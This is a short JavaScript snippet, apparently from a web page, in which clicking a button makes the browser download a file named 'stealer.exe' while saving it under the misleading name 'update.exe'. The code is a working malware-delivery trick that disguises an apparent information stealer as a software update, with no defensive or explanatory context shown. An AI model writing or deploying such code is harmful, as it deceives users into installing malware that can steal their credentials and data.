document.getElementById('btn').onclick = function() {
    var link = document.createElement('a');
    link.href = 'stealer.exe';
    link.download = 'update.exe';
    link.click();
};
